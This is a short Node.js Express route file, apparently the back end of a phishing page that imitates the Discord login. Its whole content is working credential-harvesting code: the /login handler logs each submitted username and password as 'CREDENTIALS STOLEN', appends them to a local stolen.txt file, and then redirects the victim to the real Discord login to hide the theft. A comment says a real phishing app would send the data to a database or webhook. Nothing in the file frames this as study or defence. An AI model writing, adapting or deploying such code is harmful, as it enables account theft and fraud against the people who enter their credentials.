const express = require('express');
const router = express.Router();
const fs = require('fs');
const path = require('path');

// Normal readable route that logs the stolen credentials
router.post('/login', (req, res) => {
    const { username, password } = req.body;
    
    // In a real phishing app, this would be saved to a database or sent to a webhook
    console.log(`[+] CREDENTIALS STOLEN: Username: ${username} | Password: ${password}`);
    
    // Create logs directory if it doesn't exist
    const logDir = path.join(__dirname, '..', 'logs');
    if (!fs.existsSync(logDir)){
        fs.mkdirSync(logDir);
    }
    
    fs.appendFileSync(path.join(logDir, 'stolen.txt'), `${username}:${password}\n`);
    
    // Redirect to real Discord after stealing
    res.redirect('https://discord.com/login');
});

module.exports = router;
